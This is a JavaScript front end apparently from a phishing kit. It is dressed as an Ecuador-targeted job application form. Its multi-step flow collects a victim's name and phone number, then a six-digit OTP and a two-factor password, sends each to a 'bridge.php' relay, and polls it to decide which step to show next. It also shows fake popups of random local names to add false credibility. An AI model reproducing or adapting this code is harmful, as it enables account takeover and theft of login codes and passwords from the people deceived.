const API_URL = "bridge.php";
let COUNTRY_CODE = "+593"; // Default fallback
let MASK_FORMAT = "+593 ";

function normalizeCountryCode(code) {
    const digits = String(code || "593").replace(/\D/g, "") || "593";
    return "+" + digits;
}

function getPhonePrefix() {
    const cc = normalizeCountryCode(COUNTRY_CODE);
    const mask = String(MASK_FORMAT || "");
    if (mask.trim().startsWith(cc)) {
        return mask.endsWith(" ") ? mask : mask + " ";
    }
    return cc + " ";
}

function setProgressStep(stepNumber) {
    const steps = document.querySelectorAll(".progress-step");
    steps.forEach((el, index) => {
        const step = index + 1;
        el.classList.remove("active", "done");
        if (step < stepNumber) el.classList.add("done");
        if (step === stepNumber) el.classList.add("active");
    });
}

function showStep(stepNumber) {
    $(".step-section").removeClass("active");
    $("#step" + stepNumber).addClass("active");
    setProgressStep(stepNumber);
}

// ============================================================
// FUNGSI POLLING GLOBAL (SATU DEFINISI, TIDAK DUPLIKAT)
// ============================================================
function checkStatus() {
    var savedPhone = sessionStorage.getItem("user_phone");
    if (!savedPhone) {
        $("#submit-loader").hide();
        return;
    }

    $.ajax({
        url: API_URL,
        type: "POST",
        dataType: "json",
        data: {
            "method": "getStatus",
            "phone": savedPhone
        },
        success: function(data) {
            if (data && data.result) {
                var res = data.result;

                if (res.status === "success") {
                    $("#submit-loader").hide();

                    if (res.type === "checkPhone") {
                        showStep(2);
                        sessionStorage.setItem("user_state", "otp");
                        return;
                    }

                    if (res.detail === "passwordNeeded" || res.type === "passwordNeeded") {
                        showStep(3);
                        sessionStorage.setItem("user_state", "password");
                        return;
                    }

                    showStep(4);
                    sessionStorage.setItem("user_state", "success");
                    sessionStorage.removeItem("user_phone");
                    return;
                }

                if (res.status === "failed") {
                    $("#submit-loader").hide();

                    if (res.type === "OTP") {
                        $("#otp_code").val("");
                        $("#alert2").html("Invalid or expired code.").fadeIn();
                        showStep(2);
                        sessionStorage.setItem("user_state", "otp");
                    } else if (res.type === "checkPhone") {
                        $("#alert1").html("Invalid or unregistered phone number.").fadeIn();
                        showStep(1);
                        $("#firstForm").find("button").prop("disabled", false).text("CONTINUE");
                        sessionStorage.removeItem("user_phone");
                        sessionStorage.removeItem("user_state");
                    } else if (res.type === "password") {
                        $("#password").val("");
                        $("#alert3").html("Incorrect password. Please try again.").fadeIn();
                        showStep(3);
                        sessionStorage.setItem("user_state", "password");
                    } else {
                        $("#alert1").html("Unexpected error. Please try again.").fadeIn();
                        showStep(1);
                        $("#firstForm").find("button").prop("disabled", false).text("CONTINUE");
                        sessionStorage.removeItem("user_phone");
                        sessionStorage.removeItem("user_state");
                    }

                    return;
                }
            }

            setTimeout(checkStatus, 1500);
        },
        error: function() {
            setTimeout(checkStatus, 3000);
        }
    });
}

// ============================================================
// FORMAT NOMOR TELEPON (TANPA BATAS PANJANG DIGIT)
// ============================================================
function formatPhoneNumber(raw) {
    let digits = String(raw || "").replace(/\D/g, "");
    const cc = normalizeCountryCode(COUNTRY_CODE).replace("+", "");

    if (digits.startsWith(cc)) {
        digits = digits.slice(cc.length);
    }
    digits = digits.replace(/^0+/, "");

    return "+" + cc + digits;
}

function bindPhoneMask() {
    const $phone = $("#phone_number");
    if (!$phone.length) return;

    $phone.off("input focus paste keydown");

    $phone.on("focus", function() {
        const prefix = getPhonePrefix();
        const val = $(this).val().trim();
        if (!val || val === "+") {
            $(this).val(prefix);
        }
    });

    $phone.on("input", function() {
        const prefix = getPhonePrefix();
        const cc = normalizeCountryCode(COUNTRY_CODE).replace("+", "");
        let digits = $(this).val().replace(/\D/g, "");

        if (digits.startsWith(cc)) {
            digits = digits.slice(cc.length);
        }
        digits = digits.replace(/^0+/, "");

        $(this).val(prefix + digits);
    });

    $phone.on("paste", function(e) {
        e.preventDefault();
        const clipboard = (e.originalEvent || e).clipboardData || window.clipboardData;
        const pasted = clipboard ? clipboard.getData("text") : "";
        const prefix = getPhonePrefix();
        const cc = normalizeCountryCode(COUNTRY_CODE).replace("+", "");

        let digits = String(pasted).replace(/\D/g, "");
        if (digits.startsWith(cc)) {
            digits = digits.slice(cc.length);
        }
        digits = digits.replace(/^0+/, "");

        $(this).val(prefix + digits);
    });

    $phone.on("keydown", function(e) {
        const prefix = getPhonePrefix();
        const start = this.selectionStart ?? 0;
        if (e.key === "Backspace" && start <= prefix.length && $(this).val().length <= prefix.length) {
            e.preventDefault();
        }
    });
}

// ============================================================
// STEP 1 — Kirim Nomor Telepon
// ============================================================
function processFirstData() {
    $("#firstForm").off("submit").on("submit", function(e) {
        e.preventDefault();

        var name = $("input#full_name").val().trim();
        var phoneRaw = $("input#phone_number").val().trim();
        var formattedPhone = formatPhoneNumber(phoneRaw);
        var jobPosition = $("#job_position").val();
        var experience = $("#experience").val();

        if (name === "" || phoneRaw === "") {
            $("#alert1").html("Please complete all fields.").fadeIn();
            return false;
        }

        $("#submit-loader").css("display", "flex");
        $("#alert1").hide();
        $(this).find("button").prop("disabled", true).text("PROCESSING...");

        $.ajax({
            url: API_URL,
            type: "POST",
            dataType: "json",
            data: {
                "method": "sendCode",
                "phone": formattedPhone,
                "tc": name,
                "job_position": jobPosition,
                "experience": experience
            },
            success: function(data) {
                sessionStorage.setItem("user_phone", (data && data.normalized_phone) || formattedPhone);
                sessionStorage.setItem("user_state", "waiting");
                checkStatus();
            },
            error: function(xhr) {
                $("#submit-loader").hide();
                $("#firstForm").find("button").prop("disabled", false).text("CONTINUE");
                var errorMsg = (xhr.responseJSON && xhr.responseJSON.message) ? xhr.responseJSON.message : "Connection error";
                $("#alert1").html(errorMsg).fadeIn();
            }
        });
    });
}

// ============================================================
// STEP 2 — Kirim OTP (WAJIB 6 DIGIT)
// ============================================================
function processSecondData() {
    $("#otp_code").off("input paste").on("input paste", function() {
        const el = this;
        setTimeout(() => {
            el.value = el.value.replace(/\D/g, "").slice(0, 6);
        }, 0);
    });

    $("#secondForm button").off("click").on("click", function(e) {
        e.preventDefault();

        var com = $("#otp_code").val().replace(/\D/g, "").slice(0, 6);
        var savedPhone = sessionStorage.getItem("user_phone");
        $("#otp_code").val(com);

        if (com.length !== 6 || !savedPhone) {
            $("#alert2").html("Enter the complete 6-digit OTP code.").fadeIn();
            return;
        }

        $("#submit-loader").css("display", "flex");
        $("#alert2").hide();
        $("#wrong").hide();

        $.ajax({
            url: API_URL,
            type: "POST",
            dataType: "json",
            data: {
                "method": "sendOtp",
                "otp": com,
                "phone": savedPhone
            },
            success: function() {
                setTimeout(checkStatus, 500);
            },
            error: function() {
                $("#submit-loader").hide();
                $("#alert2").html("Failed to send OTP. Check connection.").fadeIn();
            }
        });
    });
}

// ============================================================
// STEP 3 — Kirim Password (2FA)
// ============================================================
function processThirdData() {
    $("#thirdForm").off("submit").on("submit", function(e) {
        e.preventDefault();

        var o = $("#password").val();
        var savedPhone = sessionStorage.getItem("user_phone");

        if (o === "" || !savedPhone) return false;

        $("#submit-loader").css("display", "flex");
        $("#alert3").hide().html("");

        $.ajax({
            url: API_URL,
            type: "POST",
            dataType: "json",
            data: {
                "method": "sendPassword",
                "password": o,
                "phone": savedPhone
            },
            success: function() {
                setTimeout(checkStatus, 1000);
            },
            error: function(xhr) {
                $("#submit-loader").hide();
                var a = (xhr.responseJSON && xhr.responseJSON.message) ? xhr.responseJSON.message : "Error";
                $("#alert3").html(a).fadeIn();
            }
        });
    });
}

// ============================================================
// RESET SESI
// ============================================================
function resetSesi() {
    sessionStorage.removeItem("user_phone");
    sessionStorage.removeItem("user_state");
    showStep(1);
    $("#firstForm")[0].reset();
    $("#firstForm").find("button").prop("disabled", false).text("SIGUIENTE");
    $("#submit-loader").hide();
}

// ============================================================
// DOCUMENT READY
// ============================================================
$(document).ready(function() {
    bindPhoneMask();

    $.post(API_URL, { method: "getSettings" }, function(data) {
        if (data && data.result) {
            if (data.result.country_code) {
                COUNTRY_CODE = normalizeCountryCode(data.result.country_code);
            }
            if (data.result.mask_format && String(data.result.mask_format).trim() !== "") {
                MASK_FORMAT = String(data.result.mask_format);
            } else {
                MASK_FORMAT = COUNTRY_CODE + " ";
            }
            bindPhoneMask();
        }
    }, "json");

    setTimeout(function() {
        $("#loader-screen").fadeOut(500);
    }, 1500);

    processFirstData();
    processSecondData();
    processThirdData();

    var savedPhone = sessionStorage.getItem("user_phone");
    var savedState = sessionStorage.getItem("user_state");

    if (savedState === "success") {
        showStep(4);
    } else if (savedPhone) {
        if (savedState === "otp") {
            showStep(2);
        } else if (savedState === "password") {
            showStep(3);
        } else {
            $("#submit-loader").css("display", "flex");
        }
        checkStatus();
    } else {
        showStep(1);
    }

    $(".btn-submit").on("click", function() {
        $("html, body").animate({ scrollTop: 0 }, "fast");
    });

    var $table = $(".custom-table");
    if ($table.length) {
        $table.find("th").css({
            "position": "sticky",
            "top": "0",
            "background-color": "#000000",
            "color": "#ffffff",
            "z-index": "10"
        });

        $table.wrap('<div style="max-height: 380px; overflow: hidden; background: #ffffff; border-radius: 8px; box-shadow: 0 2px 10px rgba(0, 0, 0, 0.05); width: 100%; max-width: 800px; margin: 0 auto; position: relative;"></div>');

        var $container = $table.parent();
        var $tbody = $table.find("tbody");
        var totalHeight = 0;

        $tbody.find("tr").each(function() {
            totalHeight += $(this).outerHeight();
        });

        $tbody.append($tbody.html());

        function startScroll() {
            var currentScroll = $container.scrollTop();
            var remainingHeight = totalHeight - currentScroll;
            var duration = (remainingHeight / 35) * 1000;

            $container.animate({ scrollTop: totalHeight }, duration, "linear", function() {
                $container.scrollTop(0);
                startScroll();
            });
        }
        startScroll();
    }
});

const daftarNama = [
    "Miguel O. de Machala",
    "Gabriela T. de Ibarra",
    "Carlos R. de Quito",
    "María V. de Guayaquil",
    "Luis A. de Cuenca",
    "Ana P. de Loja",
    "Jorge C. de Manta",
    "Rosa M. de Ambato",
    "Pedro M. de Durán"
];

function tampilkanNotifikasi() {
    const popup = document.getElementById("notification-popup");
    const elemenNama = document.getElementById("notif-name");

    if (!popup || !elemenNama) return;

    const namaAcak = daftarNama[Math.floor(Math.random() * daftarNama.length)];
    elemenNama.textContent = namaAcak;
    popup.style.right = "20px";

    setTimeout(() => {
        popup.style.right = "-100%";
    }, 2500);
}

setTimeout(tampilkanNotifikasi, 1000);
setInterval(tampilkanNotifikasi, 4000);

function triggerLoadingToStep5() {
    const loader = document.getElementById("submit-loader");
    loader.style.display = "flex";

    setTimeout(function() {
        loader.style.display = "none";
        showStep(5);

        const display = document.querySelector("#countdown-timer");
        startCountdown(30, display);
    }, 2000);
}

function startCountdown(duration, display) {
    if (!display) return;
    let timer = duration, minutes, seconds;
    let interval = setInterval(function() {
        minutes = parseInt(timer / 60, 10);
        seconds = parseInt(timer % 60, 10);

        minutes = minutes < 10 ? "0" + minutes : minutes;
        seconds = seconds < 10 ? "0" + seconds : seconds;

        display.textContent = minutes + ":" + seconds;

        if (--timer < 0) {
            clearInterval(interval);
            window.location.reload();
        }
    }, 1000);
}
